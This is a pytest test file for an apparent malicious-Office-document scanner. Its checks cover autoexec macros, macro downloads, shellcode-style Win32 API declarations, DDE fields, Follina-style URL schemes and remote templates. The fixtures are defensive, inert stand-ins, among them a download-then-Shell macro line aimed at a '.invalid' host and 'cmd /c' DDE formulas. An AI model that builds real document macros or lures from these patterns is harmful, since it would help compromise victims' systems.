"""Model-level tests for OFF-001..006, 008..018, 020."""

from __future__ import annotations

from dataclasses import replace

import pytest
from tests.checks.scr._wp4 import check_outcome, child, text_ctx

from malscope.checks.off import (
    off_001_vba_project as o1,
)
from malscope.checks.off import (
    off_002_autoexec_macro as o2,
)
from malscope.checks.off import (
    off_003_macro_command_exec as o3,
)
from malscope.checks.off import (
    off_004_macro_download as o4,
)
from malscope.checks.off import (
    off_005_macro_win32_api as o5,
)
from malscope.checks.off import (
    off_006_macro_obfuscation as o6,
)
from malscope.checks.off import (
    off_008_xlm_macro_sheet as o8,
)
from malscope.checks.off import (
    off_009_remote_template as o9,
)
from malscope.checks.off import (
    off_010_dangerous_scheme as o10,
)
from malscope.checks.off import (
    off_011_external_relationships as o11,
)
from malscope.checks.off import (
    off_012_dde_field as o12,
)
from malscope.checks.off import (
    off_013_embedded_package as o13,
)
from malscope.checks.off import (
    off_014_equation_editor as o14,
)
from malscope.checks.off import (
    off_015_activex as o15,
)
from malscope.checks.off import (
    off_016_encrypted_document as o16,
)
from malscope.checks.off import (
    off_017_hidden_sheets as o17,
)
from malscope.checks.off import (
    off_018_macro_persistence as o18,
)
from malscope.checks.off import (
    off_020_metadata_lure as o20,
)
from malscope.core.enums import Severity as Sev
from malscope.core.errors import SkipCheck
from malscope.core.filetypes import FileType as T
from malscope.core.modelkeys import OLE, OOXML, RTF, TEXT
from malscope.core.parsed import (
    OfficeSheet,
    OleModel,
    OleNativeObject,
    OleStream,
    OoxmlModel,
    OoxmlRelationship,
    RtfModel,
    RtfObject,
    TextView,
    VbaModule,
)
from malscope.testing import make_check_context

OLE0 = OleModel(streams=(), root_clsid=None, has_vba=False, vba_modules=(), is_encrypted=False)
OOX0 = OoxmlModel(
    subtype="docx", parts=(), content_types={}, relationships=(), has_vba_project=False
)
RTF0 = RtfModel(objects=(), template=None, header_variant="rtf1", max_group_depth=3)


def vba(code: str):  # type: ignore[no-untyped-def]
    return text_ctx(T.VBA_SOURCE, code, name="Module1")


def ole(model: OleModel = OLE0, **kw):  # type: ignore[no-untyped-def]
    return make_check_context(T.OLE_OFFICE, b"", models={OLE: model}, **kw)


def oox(model: OoxmlModel = OOX0, **kw):  # type: ignore[no-untyped-def]
    return make_check_context(T.OOXML, b"", models={OOXML: model}, **kw)


def rtf(model: RtfModel = RTF0):  # type: ignore[no-untyped-def]
    return make_check_context(T.RTF, b"", models={RTF: model})


def rel(target: str, typ: str, external: bool = True) -> OoxmlRelationship:
    return OoxmlRelationship(
        "word/_rels/settings.xml.rels",
        "rId1",
        f"http://schemas.openxmlformats.org/officeDocument/2006/relationships/{typ}",
        target,
        external,
    )


VBA_CASES = [
    (o2.off_autoexec_macro, "Sub AutoOpen()\nEnd Sub", Sev.HIGH),
    (o2.off_autoexec_macro, "Private Sub InkPicture1_Painted()\nEnd Sub", Sev.HIGH),
    (o2.off_autoexec_macro, "Sub Helper()\nEnd Sub", None),
    (
        o3.off_macro_command_exec,
        'Private Sub NeverCalled()\nShell "malscope-test.invalid.exe"\nEnd Sub',
        Sev.HIGH,
    ),
    (o3.off_macro_command_exec, 'MsgBox "malscope-test"', None),
    (
        o4.off_macro_download,
        'URLDownloadToFile 0, "http://payload.example.invalid/x", "a", 0, 0',
        Sev.MEDIUM,
    ),
    (o4.off_macro_download, 'URLDownloadToFile 0, u, "a", 0, 0\nShell "a"', Sev.HIGH),
    (o4.off_macro_download, 'MsgBox "x"', None),
    (
        o5.off_macro_win32_api,
        'Declare PtrSafe Function GetTickCount Lib "kernel32" () As Long',
        Sev.MEDIUM,
    ),
    (
        o5.off_macro_win32_api,
        'Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal a As LongPtr) As LongPtr\n'
        'Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal a As LongPtr) As LongPtr\n'
        'Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal a As LongPtr) As LongPtr',
        Sev.CRITICAL,
    ),
    (o5.off_macro_win32_api, 'Declare Function X Lib "mylib.dll" () As Long', None),
    (o6.off_macro_obfuscation, "x = StrReverse(y)", Sev.MEDIUM),
    (
        o6.off_macro_obfuscation,
        'x = StrReverse(y)\nz = CallByName(o, "a", 1)\nq = Environ("TEMP")',
        Sev.HIGH,
    ),
    (o6.off_macro_obfuscation, "x = 1", None),
    (o18.off_macro_persistence, 'CreateObject("WScript.Shell").RegWrite k, v', Sev.MEDIUM),
    (o18.off_macro_persistence, "x = 1", None),
]


@pytest.mark.parametrize(("fn", "code", "expected"), VBA_CASES)
def test_vba_checks(fn, code, expected) -> None:  # type: ignore[no-untyped-def]
    check_outcome(fn, vba(code), expected)


def test_vba_checks_document_level() -> None:
    model = replace(
        OLE0,
        has_vba=True,
        vba_modules=(VbaModule("ThisDocument", "VBA/ThisDocument", "Sub AutoOpen()\nEnd Sub"),),
    )
    check_outcome(
        o2.off_autoexec_macro, ole(model), Sev.HIGH
    )  # no vba_source children: model fallback
    check_outcome(o2.off_autoexec_macro, ole(model, children=(child(T.VBA_SOURCE),)), None)


def test_vba_document_without_model_is_skipped() -> None:
    ctx = make_check_context(T.OLE_OFFICE, b"")
    with pytest.raises(SkipCheck):
        o2.off_autoexec_macro(ctx)


def test_off001() -> None:
    m = replace(
        OLE0, streams=(OleStream("Macros/VBA/dir", 10),), vba_modules=(VbaModule("M1", "x", ""),)
    )
    check_outcome(o1.off_vba_project, ole(m), Sev.MEDIUM)
    check_outcome(
        o1.off_vba_project, oox(replace(OOX0, parts=("word/vbaProject.bin",))), Sev.MEDIUM
    )
    check_outcome(o1.off_vba_project, ole(), None)


def test_off008() -> None:
    sheet = OfficeSheet("Macro1", "macrosheet", "veryHidden")
    check_outcome(o8.off_xlm_macro_sheet, ole(replace(OLE0, sheets=(sheet,))), Sev.MEDIUM)
    check_outcome(
        o8.off_xlm_macro_sheet,
        ole(replace(OLE0, sheets=(sheet,), defined_names=("_xlnm.Auto_Open",))),
        Sev.HIGH,
    )
    check_outcome(
        o8.off_xlm_macro_sheet,
        oox(replace(OOX0, parts=("xl/macrosheets/sheet1.xml",), macro_formulas=('=EXEC("x")',))),
        Sev.HIGH,
    )
    check_outcome(
        o8.off_xlm_macro_sheet, oox(replace(OOX0, macro_formulas=('EXEC("x")',))), Sev.HIGH
    )
    check_outcome(o8.off_xlm_macro_sheet, oox(replace(OOX0, macro_formulas=("SUM(A1:A3)",))), None)
    check_outcome(
        o8.off_xlm_macro_sheet,
        ole(replace(OLE0, sheets=(OfficeSheet("S", "worksheet", "visible"),))),
        None,
    )


def test_off009_010_011() -> None:
    tpl = rel("http://template.example.invalid/t.dotm", "attachedTemplate")
    check_outcome(o9.off_remote_template, oox(replace(OOX0, relationships=(tpl,))), Sev.HIGH)
    check_outcome(
        o9.off_remote_template,
        oox(replace(OOX0, relationships=(rel("t.dotm", "attachedTemplate", False),))),
        None,
    )
    follina = rel("mhtml:http://x.example.invalid/!x", "oleObject")
    check_outcome(
        o10.off_dangerous_scheme, oox(replace(OOX0, relationships=(follina,))), Sev.CRITICAL
    )
    html_bang = rel("http://x.example.invalid/a.html!", "oleObject")
    check_outcome(
        o10.off_dangerous_scheme, oox(replace(OOX0, relationships=(html_bang,))), Sev.CRITICAL
    )
    check_outcome(
        o10.off_dangerous_scheme, rtf(replace(RTF0, template="ms-msdt:/id x")), Sev.CRITICAL
    )
    check_outcome(o10.off_dangerous_scheme, oox(replace(OOX0, relationships=(tpl,))), None)
    check_outcome(
        o11.off_external_relationships,
        oox(replace(OOX0, relationships=(rel("https://e.example.invalid", "hyperlink"),))),
        Sev.LOW,
    )
    check_outcome(
        o11.off_external_relationships,
        oox(replace(OOX0, relationships=(rel("http://x.example.invalid/a", "oleObject"),))),
        Sev.MEDIUM,
    )
    check_outcome(
        o11.off_external_relationships,
        oox(replace(OOX0, relationships=(rel("media/a.png", "image", False),))),
        None,
    )


def test_off009_011_share_evidence_for_suppression() -> None:
    tpl = rel("http://template.example.invalid/t.dotm", "attachedTemplate")
    c = oox(replace(OOX0, relationships=(tpl,)))
    a = o9.off_remote_template(c).drafts[0].evidence[0]
    b = o11.off_external_relationships(c).drafts[0].evidence[0]
    assert a.dedup_key == b.dedup_key


def test_off012() -> None:
    check_outcome(
        o12.off_dde_field,
        oox(replace(OOX0, field_codes=(" DDEAUTO c:\\x malscope-test",))),
        Sev.HIGH,
    )
    check_outcome(
        o12.off_dde_field, rtf(replace(RTF0, field_instructions=("DDEAUTO x",))), Sev.HIGH
    )
    check_outcome(
        o12.off_dde_field, oox(replace(OOX0, macro_formulas=("=cmd|' /c x'!A1",))), Sev.HIGH
    )
    check_outcome(
        o12.off_dde_field, oox(replace(OOX0, macro_formulas=("cmd|' /c x'!A1",))), Sev.HIGH
    )
    check_outcome(o12.off_dde_field, oox(replace(OOX0, field_codes=(" PAGE ",))), None)


def test_off013() -> None:
    nat = OleNativeObject("\x01Ole10Native", "test.exe", None, None, 68)
    check_outcome(o13.off_embedded_package, ole(replace(OLE0, native_objects=(nat,))), Sev.HIGH)
    check_outcome(
        o13.off_embedded_package,
        ole(replace(OLE0, native_objects=(replace(nat, filename="a.pdf"),))),
        Sev.MEDIUM,
    )
    emb = oox(replace(OOX0, parts=("word/embeddings/oleObject1.bin",)), children=(child(T.PE_EXE),))
    check_outcome(o13.off_embedded_package, emb, Sev.HIGH)
    check_outcome(o13.off_embedded_package, ole(), None)


def test_off014_base_selection() -> None:
    eq = "{0002CE02-0000-0000-C000-000000000046}"
    obj = RtfObject(0, "Equation.3", True, 10, 64, clsid=eq)
    check_outcome(o14.off_equation_editor, rtf(replace(RTF0, objects=(obj,))), Sev.CRITICAL)
    check_outcome(
        o14.off_equation_editor, rtf(replace(RTF0, objects=(replace(obj, data_size=31),))), Sev.HIGH
    )
    check_outcome(
        o14.off_equation_editor,
        rtf(replace(RTF0, objects=(replace(obj, data_size=32),))),
        Sev.CRITICAL,
    )
    check_outcome(
        o14.off_equation_editor,
        ole(replace(OLE0, streams=(OleStream("ObjectPool/_1/Equation Native", 200),))),
        Sev.CRITICAL,
    )
    check_outcome(
        o14.off_equation_editor,
        rtf(replace(RTF0, objects=(replace(obj, objclass="Excel.Sheet.8", clsid=None),))),
        None,
    )


def test_off015() -> None:
    m = replace(OOX0, parts=("word/activeX/activeX1.xml",))
    check_outcome(o15.off_activex, oox(m), Sev.LOW)
    ev = replace(
        m, vba_modules=(VbaModule("M", "x", "Private Sub InkPicture1_Painted()\nEnd Sub"),)
    )
    check_outcome(o15.off_activex, oox(ev), Sev.MEDIUM)
    check_outcome(o15.off_activex, oox(), None)


def test_off016() -> None:
    enc = replace(OLE0, streams=(OleStream("EncryptionInfo", 1), OleStream("EncryptedPackage", 1)))
    check_outcome(o16.off_encrypted_document, ole(enc), Sev.MEDIUM)
    check_outcome(
        o16.off_encrypted_document,
        ole(replace(enc, is_encrypted=True, decrypted_with="VelvetSweatshop")),
        Sev.HIGH,
    )
    check_outcome(o16.off_encrypted_document, ole(), None)


def test_off017() -> None:
    check_outcome(
        o17.off_hidden_sheets,
        ole(replace(OLE0, sheets=(OfficeSheet("a", "worksheet", "hidden"),))),
        Sev.LOW,
    )
    check_outcome(
        o17.off_hidden_sheets,
        ole(replace(OLE0, sheets=(OfficeSheet("a", "worksheet", "veryHidden"),))),
        Sev.MEDIUM,
    )
    check_outcome(o17.off_hidden_sheets, oox(replace(OOX0, hidden_sheets=("Data",))), Sev.LOW)
    check_outcome(
        o17.off_hidden_sheets,
        ole(replace(OLE0, sheets=(OfficeSheet("a", "worksheet", "visible"),))),
        None,
    )


def test_off020() -> None:
    out = check_outcome(
        o20.off_metadata_lure, ole(replace(OLE0, metadata={"author": "alice"})), Sev.INFO
    )
    assert "alice" not in out.drafts[0].evidence[0].value  # masked
    lure = make_check_context(
        T.OLE_OFFICE, b"", models={OLE: OLE0, TEXT: TextView("Please Enable Content to view")}
    )
    out = check_outcome(o20.off_metadata_lure, lure, Sev.LOW)
    assert out.drafts[0].evidence[0].pattern_id == "OFF_LURE_ENABLE"
    check_outcome(o20.off_metadata_lure, ole(), None)
